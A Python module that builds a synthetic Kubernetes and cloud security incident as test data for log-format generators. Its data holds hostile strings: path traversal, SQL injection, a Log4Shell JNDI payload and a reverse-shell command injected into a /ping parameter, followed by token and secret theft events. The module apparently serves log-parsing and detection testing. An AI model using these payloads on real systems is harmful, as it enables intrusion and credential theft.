"""The incident shared by every log generator in cloud_native/log (story in logs.py). Importing seeds random and builds the web requests,
so the random sequence after import is the same for every generator."""
import json
import random
from datetime import datetime, timedelta, timezone
from pathlib import Path

out = Path(__file__).resolve().parent.parent
random.seed(17)
DAY = datetime(2026, 12, 17, tzinfo=timezone.utc)
ATTACKER = '203.0.113.66'
ADMIN = '192.0.2.10'
POD_IP = '10.244.1.23'
POD = 'countryinfo-7d9f8b6c5d-x2k4p'
NODE = 'worker-1'
CONTAINER_ID = '3f1c9e8a7b6d'


def at(hour, minute, second=0, ms=0):
    return DAY + timedelta(hours=hour, minutes=minute, seconds=second, milliseconds=ms)


def iso(t):
    return t.isoformat(timespec='milliseconds').replace('+00:00', 'Z')


def write_lines(name, lines):
    (out / name).write_text(''.join(line + '\n' for line in lines))


def jsonl(name, records):
    write_lines(name, [json.dumps(record, separators=(',', ':')) for record in records])


# Web requests: normal traffic, the scan, the Log4Shell probe and the command injection
requests = []
for i in range(40):
    t = at(8, 0, i * 13)
    path = random.choice(['/', '/data/countryinfo.json', '/favicon.ico', '/data/countryinfo.csv'])
    requests.append((t, f'198.51.100.{random.randint(2, 250)}', 'GET', path, 200, random.randint(200, 5000), 'Mozilla/5.0 (X11; Linux x86_64) Firefox/146.0'))
attacks = [
    ('GET', '/../../../../etc/passwd', 400),
    ('GET', '/data/..%2f..%2f..%2fetc%2fshadow', 404),
    ('GET', "/user?name=' OR '1'='1", 500),
    ('GET', '/.env', 404),
    ('GET', '/.git/config', 404),
    ('GET', '/wp-login.php', 404),
]
for i, (method, path, status) in enumerate(attacks):
    requests.append((at(8, 10, i * 7), ATTACKER, method, path, status, 153, 'sqlmap/1.9#stable (https://sqlmap.org)'))
requests.append((at(8, 11, 30), ATTACKER, 'GET', '/', 200, 612, '${jndi:ldap://203.0.113.66:1389/a}'))
requests.append((at(8, 12, 5), ATTACKER, 'GET', f'/ping?host=127.0.0.1;sh%20-i%20>%26%20/dev/tcp/{ATTACKER}/4444%200>%261', 200, 0, 'curl/8.11.0'))
requests.sort()


def combined(request):
    """nginx/Apache combined log line for an entry of requests."""
    t, ip, method, path, status, size, agent = request
    return f'{ip} - - [{t.strftime("%d/%b/%Y:%H:%M:%S +0000")}] "{method} {path} HTTP/1.1" {status} {size} "-" "{agent}"'


# Key events of the incident, the source for the formats that carry one record per security event (CEF, LEEF, ECS, OCSF, ...)
SA_USER = 'system:serviceaccount:test-files:default'
ADMIN_USER = 'admin@test-files.example'
TOKEN_PATH = '/var/run/secrets/kubernetes.io/serviceaccount/token'
INJECTION = f'127.0.0.1;sh -i >& /dev/tcp/{ATTACKER}/4444 0>&1'
LOG4SHELL = '${jndi:ldap://203.0.113.66:1389/a}'
TIMELINE = [
    *[{'t': t, 'id': 'web-scan', 'name': 'Web attack probe', 'severity': 5, 'category': 'web', 'src': ip, 'dst': POD_IP, 'action': method, 'outcome': status,
       'detail': {'path': path, 'user_agent': agent}}
      for t, ip, method, path, status, _, agent in requests if ip == ATTACKER and 'sqlmap' in agent],
    {'t': at(8, 11, 30), 'id': 'log4shell', 'name': 'Log4Shell JNDI lookup in User-Agent', 'severity': 7, 'category': 'web', 'src': ATTACKER, 'dst': POD_IP,
     'action': 'GET', 'outcome': 200, 'detail': {'path': '/', 'user_agent': LOG4SHELL}},
    {'t': at(8, 12, 5), 'id': 'cmd-injection', 'name': 'Command injection in /ping', 'severity': 9, 'category': 'web', 'src': ATTACKER, 'dst': POD_IP,
     'action': 'GET', 'outcome': 200, 'detail': {'path': '/ping', 'query': f'host={INJECTION}', 'user_agent': 'curl/8.11.0'}},
    {'t': at(8, 12, 6), 'id': 'shell', 'name': 'Shell spawned in container', 'severity': 8, 'category': 'process', 'src': POD_IP, 'dst': ATTACKER,
     'action': 'exec', 'outcome': 'success', 'detail': {'process': 'sh -i', 'parent': 'nginx', 'user': 'nginx', 'pod': POD, 'container_id': CONTAINER_ID}},
    {'t': at(8, 13, 1), 'id': 'token-read', 'name': 'Service account token read', 'severity': 8, 'category': 'file', 'src': POD_IP, 'dst': POD_IP,
     'action': 'read', 'outcome': 'success', 'detail': {'file': TOKEN_PATH, 'process': 'cat token', 'pod': POD}},
    {'t': at(8, 15, 2), 'id': 'k8s-list-secrets', 'name': 'Kubernetes list secrets denied', 'severity': 6, 'category': 'k8s_api', 'src': POD_IP,
     'dst': 'kube-apiserver', 'action': 'list', 'outcome': 403, 'detail': {'user': SA_USER, 'resource': 'secrets'}},
    {'t': at(8, 15, 9), 'id': 'k8s-get-secret', 'name': 'Kubernetes secret read', 'severity': 8, 'category': 'k8s_api', 'src': POD_IP, 'dst': 'kube-apiserver',
     'action': 'get', 'outcome': 200, 'detail': {'user': SA_USER, 'resource': 'secrets', 'name': 'countryinfo-db'}},
    {'t': at(8, 15, 40), 'id': 'k8s-exec', 'name': 'Kubernetes exec into pod', 'severity': 8, 'category': 'k8s_api', 'src': ATTACKER, 'dst': 'kube-apiserver',
     'action': 'create', 'outcome': 101, 'detail': {'user': SA_USER, 'resource': 'pods/exec', 'name': POD}},
    {'t': at(8, 20), 'id': 'k8s-delete-pod', 'name': 'Pod deleted by admin', 'severity': 2, 'category': 'k8s_api', 'src': ADMIN, 'dst': 'kube-apiserver',
     'action': 'delete', 'outcome': 200, 'detail': {'user': ADMIN_USER, 'resource': 'pods', 'name': POD}},
    {'t': at(8, 21), 'id': 'aws-key-used', 'name': 'Leaked AWS key used from attacker address', 'severity': 9, 'category': 'cloud_api', 'src': ATTACKER,
     'dst': 'sts.amazonaws.com', 'action': 'GetCallerIdentity', 'outcome': 'success', 'detail': {'access_key': 'AKIAIOSFODNN7EXAMPLE', 'user': 'test-files'}},
    {'t': at(8, 22, 30), 'id': 'aws-run-instances', 'name': 'GPU instances requested with the leaked key', 'severity': 7, 'category': 'cloud_api',
     'src': ATTACKER, 'dst': 'ec2.amazonaws.com', 'action': 'RunInstances', 'outcome': 'UnauthorizedOperation',
     'detail': {'access_key': 'AKIAIOSFODNN7EXAMPLE', 'user': 'test-files', 'instance_type': 'p5.48xlarge'}},
]
